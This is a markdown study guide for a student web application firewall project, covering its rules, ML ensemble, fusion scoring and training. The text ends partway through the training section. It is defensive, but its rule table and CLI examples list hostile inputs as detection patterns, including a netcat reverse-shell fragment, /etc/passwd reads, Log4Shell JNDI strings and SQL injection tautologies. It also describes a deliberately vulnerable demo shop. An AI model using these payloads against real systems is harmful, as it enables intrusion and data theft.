# CyberSentinel WAF — Learn the Project Inside Out

Welcome to your complete, code-level study guide for **CyberSentinel WAF** (`v2.0.0`).
Whether you are studying the codebase, modifying it, preparing a live demo, or defending it in an **Information Security viva/presentation**, this document walks you through **every concept, formula, file, function, and design decision** from top to bottom.

> **Companion Docs Already in This Repo:**
> - [`README.md`](../README.md) — Quick overview and benchmark summary
> - [`docs/PROJECT_GUIDE.md`](PROJECT_GUIDE.md) — High-level project guide and UI screenshots
> - [`docs/ARCHITECTURE.md`](ARCHITECTURE.md) — Concise architecture notes
> - [`evaluation/results/REPORT.md`](../evaluation/results/REPORT.md) — Full auto-generated evaluation report & charts

---

## Table of Contents
1. [How to Run Everything (Step-by-Step)](#1-how-to-run-everything-step-by-step)
2. [The Big Picture: What Problem Does CyberSentinel Solve?](#2-the-big-picture-what-problem-does-cybersentinel-solve)
3. [End-to-End Lifecycle of a Single HTTP Request (Worked Math Example)](#3-end-to-end-lifecycle-of-a-single-http-request-worked-math-example)
4. [Complete Codebase Map (Every File & Its Job)](#4-complete-codebase-map-every-file--its-job)
5. [Deep Dive 1: Request Parsing & Anti-Evasion Decoding (`waf/request.py`)](#5-deep-dive-1-request-parsing--anti-evasion-decoding-wafrequestpy)
6. [Deep Dive 2: The 151-Rule Signature Engine (`waf/rules.py`)](#6-deep-dive-2-the-151-rule-signature-engine-wafrulespy)
7. [Deep Dive 3: Feature Engineering (`waf/features.py`)](#7-deep-dive-3-feature-engineering-waffeaturespy)
8. [Deep Dive 4: The 3-Model ML Ensemble & Fast Inference (`waf/ml.py`, `waf/fastinfer.py`)](#8-deep-dive-4-the-3-model-ml-ensemble--fast-inference-wafmlpy-waffastinferpy)
9. [Deep Dive 5: Hybrid Fusion Engine & Guards (`waf/engine.py`)](#9-deep-dive-5-hybrid-fusion-engine--guards-wafenginepy)
10. [Deep Dive 6: Training Pipeline & Datasets (`waf/dataset.py`, `waf/synth.py`, `waf/train.py`)](#10-deep-dive-6-training-pipeline--datasets-wafdatasetpy-wafsynthpy-waftrainpy)
11. [Deep Dive 7: Reverse-Proxy Gateway, Store & Dashboard (`waf/api.py`, `waf/store.py`)](#11-deep-dive-7-reverse-proxy-gateway-store--dashboard-wafapipy-wafstorepy)
12. [Deep Dive 8: Vulnerable Demo Shop & 5-Part Evaluation (`demo_app/`, `evaluation/`)](#12-deep-dive-8-vulnerable-demo-shop--5-part-evaluation-demo_app-evaluation)
13. [Hands-On Exercises (Try These Right Now!)](#13-hands-on-exercises-try-these-right-now)
14. [Viva / Presentation Q&A Bank (15 Questions & Answers)](#14-viva--presentation-qa-bank-15-questions--answers)

---

## 1. How to Run Everything (Step-by-Step)

Open **PowerShell** inside the project folder:

```powershell
cd "E:\7th semester\Inforamtion Security\web-application-firewall"
```

### A. Install Dependencies (One-time setup)
```powershell
pip install -r requirements.txt
```

*(Optional tip: The pre-trained `models/waf_model.joblib` was saved with scikit-learn 1.7.2. If your Python has scikit-learn 1.8+, you may see a harmless `InconsistentVersionWarning`. Run `python -m waf train` once — takes ~90 seconds — to re-save the model cleanly for your exact scikit-learn version.)*

### B. Start the Full Demo (WAF + Vulnerable Shop + Dashboard)
```powershell
python -m waf up
```
What this single command does (`waf/__main__.py`):
1. Verifies `models/waf_model.joblib` loads properly (auto-trains if missing or incompatible).
2. Starts the deliberately vulnerable **ShopDemo** app on `http://127.0.0.1:9000`.
3. Starts the **CyberSentinel WAF Gateway** on `http://127.0.0.1:8000` forwarding clean requests to `:9000`.
4. Automatically opens your browser to the live **Dashboard** (`http://127.0.0.1:8000/__waf/`).
5. Press `Ctrl+C` in PowerShell to stop both servers cleanly.

| URL | What You See |
|---|---|
| `http://127.0.0.1:8000/` | **Protected Shop** (traffic passes through CyberSentinel WAF) |
| `http://127.0.0.1:9000/` | **Unprotected Shop** (direct access — attacks actually exploit it!) |
| `http://127.0.0.1:8000/__waf/` | **Live WAF Dashboard & Attack Lab** |
| `http://127.0.0.1:8000/__waf/docs` | **Swagger / OpenAPI interactive API docs** |

### C. All CLI Commands Reference
Every command runs via `python -m waf <subcommand>`:

```powershell
# 1. Start demo shop + WAF + open browser dashboard
python -m waf up
python -m waf up --no-browser

# 2. Test a single URL payload directly from the terminal (prints full JSON verdict)
python -m waf check "/search?q=' OR 1=1--"
python -m waf check "/login" --method POST --body "username=admin'--&password=x"

# 3. Protect ANY other web app you build (e.g., Node/React/Django running on port 3000)
python -m waf serve --host 127.0.0.1 --port 8000 --upstream http://127.0.0.1:3000 --workers 4

# 4. Run ONLY the vulnerable demo shop on :9000
python -m waf demo

# 5. Retrain all 3 ML models from scratch (~90 seconds)
python -m waf train

# 6. Run the automated test suite (105 tests)
python -m pytest

# 7. Run the benchmark evaluation suite (regenerates evaluation/results/REPORT.md & PNG charts)
python -m waf eval --quick    # fast partial run
python -m waf eval            # full 5-part benchmark
```

### D. Environment Variables (Runtime Configuration)
You can set these in PowerShell before running `python -m waf serve` or `up`:

```powershell
$env:WAF_MODE = "block"          # "block" (returns HTTP 403) or "monitor" (logs attacks, forwards traffic)
$env:WAF_PARANOIA = "2"          # 1 = Relaxed (0.65), 2 = Balanced (0.50), 3 = Strict (0.35)
$env:WAF_RATE_LIMIT = "600"      # Max requests/minute per IP (0 = disabled)
$env:WAF_UPSTREAM = "http://127.0.0.1:9000"
$env:WAF_ADMIN_TOKEN = "secret"  # Requires X-Admin-Token header to change config or clear logs
$env:WAF_TRUST_PROXY = "1"       # Trust X-Forwarded-For header when behind nginx/load balancer
```

---

## 2. The Big Picture: What Problem Does CyberSentinel Solve?

A **Web Application Firewall (WAF)** sits at **Layer 7 (HTTP/Application Layer)** as a **Reverse Proxy** in front of a web server. Instead of clients talking directly to the web application, clients talk to the WAF:

```text
                         ┌────────────────── CyberSentinel WAF (:8000) ──────────────────┐
                         │                                                               │
Client / Attacker ──────►│  Data Plane (/*)                                              │
                         │   Rate Limit ─► Extract & Decode ─► 151 Rules ─► 3 ML Models  │
                         │                        │                                      │
                         │            Hybrid Score >= Threshold?                         │
                         │               ├── YES (Block Mode) ──► HTTP 403 Block Page    │
                         │               └── NO  (Allowed)    ──► Forward via httpx ─────┼──► Web App (:9000)
                         │                                                               │
Admin Browser ──────────►│  Control Plane (/__waf/*)                                     │
                         │   Live Dashboard, Attack Lab, Stats/Events/Config REST API    │
                         └───────────────────────────────────────────────────────────────┘
```

### Why Hybrid (Rules + Machine Learning)?
Neither signature rules alone nor machine learning alone makes a great WAF:

1. **Signature Rules Alone (Classic WAFs like regex filters):**
   - **Strengths:** Deterministic, fast (~0.5 ms), human-explainable (`sqli-union` matched `UNION SELECT`), zero training data needed for 19 OWASP attack categories.
   - **Weaknesses:** Blind to malformed/anomalous requests without a known keyword; vulnerable to novel obfuscations; weak rules (like matching the word `select` or `script` in English sentences) cause false positives.
2. **Machine Learning Alone:**
   - **Strengths:** Learns the statistical and character-level distribution of normal vs. tampered HTTP traffic; catches anomalous/zero-day parameter tampering (on CSIC-2010, rules alone catch ~21% while ML catches ~81% overall / **98.8%** of data-carrying attacks); understands context so benign English prose isn't blocked.
   - **Weaknesses:** Only knows attack families present in its training dataset (CSIC-2010 predates Log4Shell, Prototype Pollution, modern cloud SSRF); harder to explain to an admin.
3. **CyberSentinel's Hybrid Design:**
   - Combines **151 anti-evasion rules** across **19 attack categories** with a **3-model ML ensemble** so known attacks are caught with clear explanations, disguised/anomalous attacks are caught statistically, and weak rule triggers are cross-checked by ML to prevent false positives — all in **~3.2 ms per request**.

---

## 3. End-to-End Lifecycle of a Single HTTP Request (Worked Math Example)

Let's trace an actual malicious request from wire to verdict:
```http
GET /search?q='%20OR%201=1-- HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0
```

### Step 1: Gateway Interception (`waf/api.py` → `gateway()` & `_handle()`)
- FastAPI catches `GET /search` in the catch-all route `/{path:path}` (because it doesn't start with `/__waf/`).
- Checks body size (`<= 8 MB`, otherwise returns `HTTP 413`).
- Preserves raw wire bytes for path (`/search`) and query (`q='%20OR%201=1--`) from ASGI `request.scope`.
- Dispatches `_handle(...)` to a worker thread (`run_in_threadpool`).
- Checks `RateLimiter.allow(ip)` (if rate limit exceeded, returns `HTTP 429`).

### Step 2: Field Extraction (`waf/request.py` → `extract_fields()`)
Extracts every client-controlled `(location, raw_value)` pair:
- `("path", "/search")`
- `("query", "q")`
- `("query", "'%20OR%201=1--")`
- `("header:user-agent", "Mozilla/5.0")`

### Step 3: Multi-Layer Anti-Evasion Decoding (`waf/request.py` → `decode_layers()`)
For `"'%20OR%201=1--"`:
- Layer 1 unquotes `%20` → `"' OR 1=1--"`.
- Layer 2 sees no further changes and stops (`layers = 1`).
- Null bytes (`\x00`) are stripped.

Four matching **views** are built (`waf/rules.py`):
- `"r"` (raw): `"'%20OR%201=1--"`
- `"d"` (decoded lowercase): `"' or 1=1--"`
- `"c"` (canonical — SQL `/*...*/` comments replaced by space, whitespace collapsed): `"' or 1=1--"`
- `"n"` (no-comment — SQL `/*...*/` comments deleted completely, catches `UN/**/ION` → `union`): `"' or 1=1--"`

### Step 4: Signature Rules & Noisy-OR Scoring (`waf/rules.py` → `run_rules()`)
- Pre-filter `_SUSPECT` sees `'` and `or ... =`, so it runs the 151 rules.
- Two rules match in `query`:
  1. `sqli-tautology-quote` (`weight = 0.90`) — matches `' or 1=1`
  2. `sqli-tautology-num` (`weight = 0.90`) — matches `or 1=1`
- **Noisy-OR combination formula:**
  $$\text{rule\_score} = 1 - \prod_{i} (1 - w_i) = 1 - (1 - 0.90)(1 - 0.90) = 1 - (0.10 \times 0.10) = 0.99$$
- `top_category = "sqli"`.

### Step 5: Feature Extraction (`waf/features.py` → `featurize()`)
Produces two representations for ML:
1. **Normalized ML Text (`ml_text`):**
   - Replaces `/search` with its generic shape `path_shape("/search") -> "/seg"` so ML never memorizes site-specific URL names!
   - Result: `"get | /seg | q | ' or 1=1--"`
2. **Numeric Feature Vector (`82 features`):**
   - **60 Lexical features** (`LEX_NAMES`): length, Shannon character entropy, bigram entropy, special-char ratios, decoding layers (`1`), SQL keyword count (`1` for `or`), individual counts of 31 special characters (`'`=1, `=`=1, `-`=2, etc.).
   - **22 Rule features** (`RULE_NAMES`): `rule_score` (`0.99`), `rule_count` (`2`), `rule_max` (`0.90`), plus the 19 per-category rule scores (`cat_sqli = 0.99`, others `0.0`).

### Step 6: 3-Model ML Ensemble (`waf/ml.py` → `predict_one()`)
1. **TF-IDF Char 2–5-gram + Logistic Regression (`p_lr`):** scores `"get | /seg | q | ' or 1=1--"` → **`0.9255`**
2. **Fast HistGradientBoosting (`p_gb` via `FastHGB`):** walks decision trees on the 82 numeric features in 0.3 ms → **`0.9186`**
3. **Fast Isolation Forest (`anomaly` via `FastIso`):** compares the 60 lexical features against benign-only percentile distribution → **`0.3803`**
4. **Ensemble combination:**
   $$p_{\text{linear}} = 0.45 \cdot p_{\text{lr}} + 0.45 \cdot p_{\text{gb}} + 0.10 \cdot \text{anomaly} = 0.45(0.9255) + 0.45(0.9186) + 0.10(0.3803) = 0.8679$$
   $$p_{\text{ml}} = \max\big(p_{\text{linear}},\; 0.98 \cdot \min(p_{\text{lr}}, p_{\text{gb}})\big) = \max(0.8679,\; 0.98 \times 0.9186) = \mathbf{0.9002}$$
   *(Notice why that `max(..., 0.98 * min(p_lr, p_gb))` guard exists: when BOTH supervised classifiers are >91% sure it's an attack, a low novelty/anomaly score must not dilute their confidence!)*

### Step 7: Hybrid Fusion & Verdict (`waf/engine.py` → `Engine.fuse()` & `inspect()`)
- Formula:
  $$\text{score} = \max\big(\text{ml\_score},\; 0.5 \cdot (\text{rule\_score} + \text{ml\_score}),\; \text{rule\_score if rule\_score} \ge 0.85\big)$$
  $$\text{score} = \max(0.9002,\; 0.9451,\; 0.9900) = \mathbf{0.9900}$$
- Compare against Paranoia 2 (Balanced) threshold (`0.50`):
  - `0.9900 >= 0.50` → **`action = "block"`**.
- Total inspection time: **~2.8 ms**.

### Step 8: Logging & Response (`waf/store.py` & `waf/api.py`)
- Recorded to in-memory `EventStore` (for live dashboard charts) AND appended to `data/events.jsonl`.
- In **Block mode**, returns `HTTP 403` with the dark HTML block page, reference ID, and header `X-WAF-Action: blocked`. The vulnerable upstream app **never sees the request**.

---

## 4. Complete Codebase Map (Every File & Its Job)

```text
web-application-firewall/
├── waf/                         # CORE PRODUCT PACKAGE
│   ├── __init__.py              # Package version (__version__ = "2.0.0")
│   ├── __main__.py              # CLI router: train | serve | demo | up | eval | check
│   ├── request.py               # Request dataclass, multi-layer decoding, field extractor, CSIC parser
│   ├── rules.py                 # 151 regex rules across 19 categories, pre-filters, Noisy-OR scorer
│   ├── features.py              # ML text builder + 60 lexical features + 22 rule features = 82 features
│   ├── ml.py                    # MLLayer: TF-IDF+LogReg, HistGradientBoosting, IsolationForest
│   ├── fastinfer.py             # Pure-Python tree walkers (FastHGB, FastIso) -> 30x lower latency
│   ├── engine.py                # Engine & Decision: hybrid fusion formula, paranoia thresholds, reasons
│   ├── store.py                 # Thread-safe EventStore (ring buffer + 5s buckets + JSONL) & RateLimiter
│   ├── api.py                   # FastAPI reverse proxy (/*) + admin control API (/__waf/api/*)
│   ├── dataset.py               # Deterministic CSIC-2010 train/test splitter (no data leakage)
│   ├── synth.py                 # Synthetic benign traffic generator (forms, JSON, static assets, XML)
│   ├── train.py                 # Full model training pipeline -> saves models/waf_model.joblib
│   └── static/
│       └── index.html           # Zero-dependency dark-mode SPA Dashboard + Attack Lab
│
├── demo_app/                    # DELIBERATELY VULNERABLE TARGET APP
│   ├── app.py                   # FastAPI + SQLite shop with 12 vulnerability endpoints & EXPLOITED tags
│   ├── secret.txt               # Target file outside public/ for path traversal demonstration
│   └── public/                  # Normal text files served by /files?name=...
│
├── evaluation/                  # BENCHMARKING & SCIENTIFIC EVALUATION
│   ├── corpus.py                # 3,046 self-made samples (classic, evasive, novel attacks + normal/hard benign)
│   ├── blind.py                 # 270 blind hold-out samples written AFTER freezing WAF rules & ML
│   ├── run_eval.py              # Runs Parts A–E, computes ROC-AUC/F1/latency, plots fig1–fig4, writes REPORT.md
│   └── results/                 # Output: REPORT.md, results.json, predictions.csv, fig1..fig4.png
│
├── tests/                       # AUTOMATED PYTEST SUITE (105 TESTS)
│   ├── conftest.py              # Shared test fixtures (preloaded Engine, test clients)
│   ├── test_request.py          # Decoding layers, '+' handling, JSON/XML/form extraction, CSIC parser
│   ├── test_rules.py            # 19-category detection, benign safety, deduplication, ReDoS timing guard
│   ├── test_ml.py               # FastHGB/FastIso bit-equivalence (1e-9) with scikit-learn, save/load
│   ├── test_engine.py           # Fusion math, paranoia levels, monitor mode, no-data guard, latency budget
│   └── test_api.py              # Reverse proxy headers/cookies/bodies, 403/413/429/502, admin auth
│
├── data/
│   ├── csic2010/                # Public Spanish e-commerce HTTP dataset (normalTraining, normalTest, anomalousTest)
│   └── events.jsonl             # Persistent audit log of blocked requests
│
└── models/
    ├── waf_model.joblib         # Compressed trained MLLayer bundle (~6 MB)
    └── model_meta.json          # Metadata: 65,732 training samples, 82 features, training timestamp
```

---

## 5. Deep Dive 1: Request Parsing & Anti-Evasion Decoding (`waf/request.py`)

Attackers rarely send raw `<script>` or `UNION SELECT`; they hide payloads using **evasion techniques**. `waf/request.py` defeats these systematically:

### 1. Where Can Attacks Hide? (`extract_fields`)
`extract_fields(req)` pulls every attacker-controllable string out of an HTTP request:
- **URL Path:** `("path", req.path)` — catches `/.env`, `/.git/config`, `/../../etc/passwd`.
- **Query String:** splits on `&` and extracts **both keys and values** (`("query", k)` and `("query", v)`), because attackers sometimes put payloads in parameter names (e.g., `/?user[$ne]=admin`).
- **Request Body:**
  - **JSON** (`Content-Type: application/json` or starts with `{`/`[`): recursively flattens every key and value via `_flatten_json()`, *plus* keeps `("body:json", body)` as a whole string to catch multi-key attacks like Prototype Pollution (`{"constructor": {"prototype": ...}}`).
  - **XML** (`xml` content-type or starts with `<`): kept as `("body:xml", body)` for XXE / SOAP inspection.
  - **URL-encoded Form** (`key=val&key2=val2`): splits keys and values just like query strings.
  - **Plain/Raw Body:** inspected directly as `("body", body)`.
- **Selected Headers:** inspects `User-Agent`, `Referer`, `Cookie`, `Origin`, `Accept-Language`, and any `X-*` header (e.g., `X-Forwarded-For`, `X-Api-Version`, where Log4Shell `${jndi:...}` and SQLi often target logging systems).

### 2. Multi-Layer Decoding (`decode_layers`)
Runs up to `max_rounds = 4` passes until the string stops changing:
1. IIS-style Unicode `%uXXXX` → character (e.g. `%u003c` → `<`).
2. URL percent-decoding:
   - **Crucial detail on Round 0 vs Round 1+:** Round 0 uses `unquote_plus` (because `+` means space on the HTTP wire), while Rounds 1–3 use `unquote` (so a literal `%2B` decoded in Round 0 stays `+` instead of turning into a space!).
3. Hex escapes `\xXX` and Unicode escapes `\uXXXX`.
4. HTML entities via `html.unescape` (`&lt;`, `&#60;`, `&#x3c;` → `<`).
5. Strips null bytes (`\x00`), which C-backed servers historically used to truncate strings (`/etc/passwd%00.jpg`).
6. Caps each field to `MAX_FIELD = 16,384` chars so a huge field cannot stall decoding or regexes.

It also returns `layers` (how many decoding passes occurred). If `layers >= 3`, `waf/rules.py` automatically triggers the `evasion-layers` rule (`weight = 0.55`) because legitimate browsers don't triple-encode inputs.

### 3. Path Shape Generalization (`path_shape`)
```python
path_shape("/shop/item.jsp")   # -> "/seg/seg"
path_shape("/api/v1/users/42") # -> "/seg/seg/seg/seg"
path_shape("/../../etc/passwd")# -> "/../../seg/seg"
```
Why? All attacks in CSIC-2010 hit URLs like `/tienda1/publico/anadir.jsp`. Without `path_shape()`, the ML model would memorize `"tienda1 = dangerous"` and fail on `/products` or `/login`! Replacing normal alphanumeric segments with `"seg"` forces ML to learn **structural anomalies** (`..`, unusual characters) and **payload patterns** rather than website-specific page names.

---

## 6. Deep Dive 2: The 151-Rule Signature Engine (`waf/rules.py`)

### 1. The 19 Attack Categories
| Category Key | Display Name | What It Catches (Examples) |
|---|---|---|
| `sqli` | SQL Injection | `UNION SELECT`, `' OR 1=1--`, `SLEEP(5)`, `WAITFOR DELAY`, `information_schema`, `xp_cmdshell` |
| `xss` | Cross-Site Scripting | `<script>`, `onerror=`, `javascript:`, `<svg onload=...>`, `document.cookie`, `String.fromCharCode` |
| `path_traversal` | Path Traversal / LFI | `../../`, `....//`, overlong UTF-8 `%c0%af`, `/etc/passwd`, `win.ini`, `php://filter`, `%00` |
| `cmd_injection` | OS Command Injection | `; whoami`, `\| nc -e /bin/sh`, `$(cat /etc/passwd)`, `` `id` ``, `${IFS}`, `powershell -enc` |
| `rce` | Code Injection / RCE | `<?php`, `eval()`, `os.system()`, `__subclasses__`, `child_process`, `Runtime.getRuntime().exec`, web shells |
| `ssrf` | Server-Side Request Forgery | `http://127.0.0.1`, `localhost`, `169.254.169.254` (AWS/GCP metadata), hex/octal loopback `0x7f000001`, `gopher://`, `nip.io` |
| `xxe` | XML External Entity | `<!ENTITY`, `<!DOCTYPE ... SYSTEM`, parameter entities `%xxe;`, `xi:include` |
| `ssti` | Template Injection | `{{7*7}}`, `{{config}}`, `__mro__`, `${T(java.lang.Runtime)}`, `<%= system(...) %>`, FreeMarker/OGNL |
| `deserialization` | Insecure Deserialization | PHP `O:4:"User":...`, Java Base64 magic `rO0AB` / `aced0005`, `ysoserial`, Python `!!python/object` / `__reduce__`, .NET `$type` |
| `nosql` | NoSQL Injection | MongoDB `$ne`, `$gt`, `$regex`, `$where`, `[$ne]=` query keys |
| `ldap_xpath` | LDAP / XPath Injection | `*)(|(uid=*))`, `count(/)`, `substring(name(),...)` |
| `crlf` | CRLF / Header Injection | `\r\nSet-Cookie:`, `\r\nLocation:`, HTTP response splitting `\r\n\r\n<script>` |
| `ssi` | Server-Side Include | `<!--#exec cmd="..."-->`, `<!--#include ...-->`, `<esi:include>` |
| `java_exploit` | Log4Shell / OGNL / Shellshock | `${jndi:ldap://...}`, `${${lower:j}ndi:...}`, `class.module.classLoader` (Spring4Shell), `() { :; };` (Shellshock) |
| `proto_pollution` | Prototype Pollution | `__proto__`, `constructor.prototype` |
| `scanner` | Attack Tool / Scanner | `sqlmap`, `nikto`, `acunetix`, `nuclei`, `burpsuite`, `masscan` in `User-Agent` / `X-*` headers |
| `overflow` | Buffer Overflow / Format String | 256+ repeated chars, `\x90` NOP sleds, `%s%s%s%s` / `%n%n`, raw shellcode `\x..` |
| `recon` | Reconnaissance / Info Disclosure | `/.git/`, `/.env`, `/phpinfo.php`, `/actuator/heapdump`, `/wp-admin`, `/phpmyadmin`, `backup.sql` |
| `protocol` | Protocol Violation | Unexpected HTTP verbs, URL > 8 KB, 3+ encoding layers |

### 2. The 4 Matching Views (`c`, `n`, `d`, `r`)
Why run rules on different views of the same value?
- **`c` (Canonical):** comments turned into a space (`SELECT/*foo*/FROM` → `select from`), lowercased, whitespace collapsed.
- **`n` (No-comment):** comments deleted with empty string (`UN/**/ION SEL/**/ECT` → `union select`).
- **`d` (Decoded):** lowercased decoded string with `\r\n` newlines preserved (essential for CRLF header injection and multiline command injection!).
- **`r` (Raw):** original un-decoded wire string (essential for catching `%00` null bytes, `%c0%af` overlong UTF-8, Base64 Java magic `rO0AB` case-sensitively, or `&lt;script`).

### 3. Fast Pre-Filtering (`_SUSPECT` & `_SUSPECT_HDR`)
Running 151 regexes on every harmless parameter (`page=2`, `lang=en`, `color=blue`) would waste CPU.
- Before running all 151 rules, `evaluate_value()` checks a single compiled regex `_SUSPECT` (or `_SUSPECT_HDR` for headers, since `User-Agent` strings naturally contain `;`, `(`, `)`).
- If a short value (`< 300` chars) has zero suspicious characters or keywords, the rule loop is skipped in microseconds!

### 4. Scopes, Skips & Deduplication
- `scope="header:user-agent"` ensures scanner rules (`sqlmap`, `nikto`) only fire on `User-Agent`, not if a blog post mentions Nikto.
- `skip="header:"` on SSRF rules prevents a normal browser header `Referer: http://localhost:8000/products` from blocking local development!
- `seen: set` ensures each rule ID is counted **at most once per request**, so sending `?a=1&b=2` with the same weak pattern in 5 parameters doesn't artificially multiply a single rule against itself.

### 5. Noisy-OR Scoring
Instead of adding rule weights linearly, CyberSentinel treats each matched rule weight $w_i \in (0, 1]$ as an independent probability of malice:
$$S_{\text{rules}} = 1 - \prod_{i=1}^{k} (1 - w_i)$$
- If one strong rule matches ($w = 0.95$), $S_{\text{rules}} = 0.95$ (blocks immediately).
- If one weak rule matches ($w = 0.45$, e.g. `"select ... from"` in a sentence `"Please select a size from the list"`), $S_{\text{rules}} = 0.45$ (below the `0.50` threshold — will NOT block unless ML agrees!).
- If two medium rules match ($w_1 = 0.60, w_2 = 0.60$), $S_{\text{rules}} = 1 - (0.4 \times 0.4) = 0.84$ (evidence compounds naturally while staying bounded in $[0, 1)$).

---

## 7. Deep Dive 3: Feature Engineering (`waf/features.py`)

To let Machine Learning inspect an HTTP request, `featurize(req, rr)` converts the request + rule output into:
1. **`text` (`str`):** `"method | /seg/seg | decoded_field_1 | decoded_field_2 ..."` (capped at 2,500 chars) for character n-gram analysis.
2. **`lex` (`60 floats`):** pure lexical/statistical features of the request (NO rule info, NO header counts):
   - **29 structural & statistical metrics:** total length, field count, max/mean value length, query parameter count, path length & slash depth, query length, body length, `is_post`, `is_get`, **Shannon character entropy**, **bigram entropy**, ratios of letters / digits / uppercase / whitespace / special chars / non-ASCII bytes, decoding `layers`, `has_null` byte flag, distinct special-character count, longest repeated-character run (`max_run`, catches buffer overflows), `../` count, `%` count, SQL/Script/Command keyword counts, max key length.
   - **31 individual special-character counts (`sp_0`..`sp_30`):** exact counts of `' " < > ; | & $ ` ( ) { } [ ] \ / = % : @ ! * # ^ ~ ? + - , .`
3. **`full` (`82 floats`):** `lex` (60) concatenated with `rule_vector` (22):
   - `rule_score`, `rule_count`, `rule_max`, and the 19 per-category scores (`cat_sqli` .. `cat_protocol`).

> **Real Engineering Lesson (Why Header Count Is Excluded):**
> Notice lines 52–53 of `waf/features.py`: `if loc.startswith("header:") ... continue`.
> An early version included the *number of HTTP headers* as an ML feature. In offline evaluation it scored great, because CSIC-2010 requests had ~10 headers and synthetic requests had 2–3. When tested over real HTTP, browsers sent 6–8 headers and **12% of real benign traffic got blocked!** Removing header metadata from ML fixed this completely.

---

## 8. Deep Dive 4: The 3-Model ML Ensemble & Fast Inference (`waf/ml.py`, `waf/fastinfer.py`)

### Why Three Different Models?
Each model in `MLLayer` has a distinct inductive bias:

| # | Model | Weight | Input | What It Excels At |
|---|---|---|---|---|
| 1 | **TF-IDF Character 2–5-grams + Logistic Regression** (`C=8.0`, up to 250,000 char n-grams, sublinear TF) | `0.45` | `ml_text` string | Spots suspicious character substrings (`' or `, `../`, `%00`, `<svg`, `jndi:`) even with typos or partial obfuscation. |
| 2 | **HistGradientBoostingClassifier** (`max_iter=250`, `max_leaf_nodes=31`) | `0.45` | All `82` numeric features (`60` lexical + `22` rule) | Learns non-linear combinations (e.g., *"a weak `sqli-select-from` rule (0.45) WITH normal English letter ratio & zero quotes = Benign; WITH high symbol ratio & entropy = Attack"*). |
| 3 | **IsolationForest** (`200` trees, `max_samples=4096`) | `0.10` | `60` lexical features (**trained on benign traffic ONLY**) | Unsupervised novelty detector. Maps anomaly score against benign training percentiles: only the top 3% most unusual requests (`pct > 0.97`) get a non-zero score `(pct - 0.97) / 0.03` clipped to `[0, 1]`. |

### Why `waf/fastinfer.py` Exists (30x Speedup!)
Calling `sklearn_model.predict_proba( single_row )` inside a live web proxy has a hidden trap: scikit-learn validates numpy dtypes, builds 2D arrays, and initializes OpenMP/joblib thread structures on every call — costing **10–20 ms per request** even when walking 200 tiny trees takes microseconds!

`waf/fastinfer.py` solves this brilliantly:
- At startup (`MLLayer.prepare()`), **`FastHGB`** extracts the fitted `HistGradientBoostingClassifier` tree arrays (`is_leaf`, `feature_idx`, `num_threshold`, `left`, `right`, `value`) into plain Python tuples/lists, and **`FastIso`** extracts the `IsolationForest` trees and precomputes the harmonic path-length normalization `_c(n)`.
- At request time (`predict_one()`), plain Python `while` loops walk the trees directly on a Python `list` of floats in **~0.3 ms**!
- `tests/test_ml.py` proves `FastHGB` and `FastIso` match scikit-learn's `predict_proba` / `score_samples` to within **`1e-9`** (floating-point bit equivalence).

---

## 9. Deep Dive 5: Hybrid Fusion Engine & Guards (`waf/engine.py`)

`Engine.inspect(req)` brings rules and ML together with three carefully engineered safeguards:

### 1. The Hybrid Fusion Formula (`Engine.fuse`)
```python
s = max(ml_score, 0.5 * (rule_score + ml_score))
if rule_score >= 0.85:   # STRONG_RULE
    s = max(s, rule_score)
```
Let's check all 4 cases to see why this formula works so well:
- **Case 1: High-confidence rule (`rule = 0.95`, `ml = 0.10`)** — e.g., Log4Shell `${jndi:ldap://...}` (which wasn't in the 2010 ML training data). Since `rule >= 0.85`, `score = 0.95` → **Blocked!**
- **Case 2: Pure ML anomaly (`rule = 0.00`, `ml = 0.88`)** — e.g., tampered parameter overflow from CSIC-2010 with no regex signature. `max(0.88, 0.44)` → `score = 0.88` → **Blocked!**
- **Case 3: False-positive prone weak rule on harmless prose (`rule = 0.45`, `ml = 0.04`)** — e.g., customer review `"Please select a size from the dropdown"`. `rule < 0.85`, so `score = max(0.04, 0.5*(0.45 + 0.04)) = 0.245 < 0.50` → **Allowed!** (No false positive!)
- **Case 4: Weak rule + suspicious ML (`rule = 0.55`, `ml = 0.48`)** — neither alone is high, or ML is borderline, `0.5*(0.55 + 0.48) = 0.515 >= 0.50` → **Blocked!**

### 2. The No-Data Guard (`cap_no_data`)
What about `GET /`, `GET /about`, or `GET /static/app.js` where `query == ""` and `body == ""`?
- There are no query/body parameters to inject into (and path attacks like `/.env` or `/../../etc/passwd` are already caught by high-weight path rules!).
- Because CSIC-2010 weirdly labeled some empty `GET /` requests as "anomalous", an unguarded ML model might assign `0.55` to a plain homepage visit.
- `cap_no_data(p)` caps `ml_score` at `0.45` (below the Balanced `0.50` threshold) on parameterless requests *unless* ML is extremely confident (`p >= 0.85`).

### 3. Paranoia / Sensitivity Levels & Monitor Mode
- **Paranoia 1 (Relaxed):** `threshold = 0.65` (fewer false positives)
- **Paranoia 2 (Balanced — Default):** `threshold = 0.50`
- **Paranoia 3 (Strict):** `threshold = 0.35` (maximum security, blocks even weak signals)
- **Block Mode vs. Monitor Mode:**
  - `is_attack = (score >= threshold)` sets `action = "block"` or `"allow"`.
  - `blocked = is_attack and (self.mode == "block")`.
  - In **Monitor Mode**, `action` is still `"block"` (so the dashboard records the attack and shows a yellow `DETECTED` badge), `X-WAF-Action: monitored-attack` is added, **but `blocked` is `False`**, allowing organizations to test the WAF safely in production before turning blocking on!

---

## 10. Deep Dive 6: Training Pipeline & Datasets (`waf/dataset.py`, `waf/synth.py`, `waf/train.py`)

When you run `python -m waf train`:

1. **Deterministic CSIC-2010 Split (`waf/dataset.py`):**
   - `data/csic2010/` has 3 files: `normalTrafficTraining.txt` (36,000 benign), `normalTrafficTest.txt` (36,000 benign), and `anomalousTrafficTest.txt` (25,065 attacks).
   - **Train split:** `normalTrafficTraining.txt` + **even-ID** attacks (`rid % 2 == 0` → 12,532 attacks).
   - **Test (Hold-out) split:** `normalTrafficTest.txt` + **odd-ID** attacks (`rid % 2 == 1` → 12,533 attacks).
   - Zero overlap between training and evaluation!
2. **Synthetic Benign Augmentation (`waf/synth.py`):**
   - CSIC-2010 comes from **one Spanish online shop** (`tienda1`). Training only on CSIC makes ML think *any English text, JSON API, or static asset path* is anomalous!
   - `waf/synth.py` generates **17,200 diverse benign requests** (never synthetic attacks — all ML attack knowledge comes strictly from real CSIC-2010 data):
     - `12,000` general GET/POST/JSON requests (`benign_requests`) — includes tricky benign sentences like *"My name is O'Brien"*, *"Looking for a union jack flag"*, *"Select all items from the last order"*.
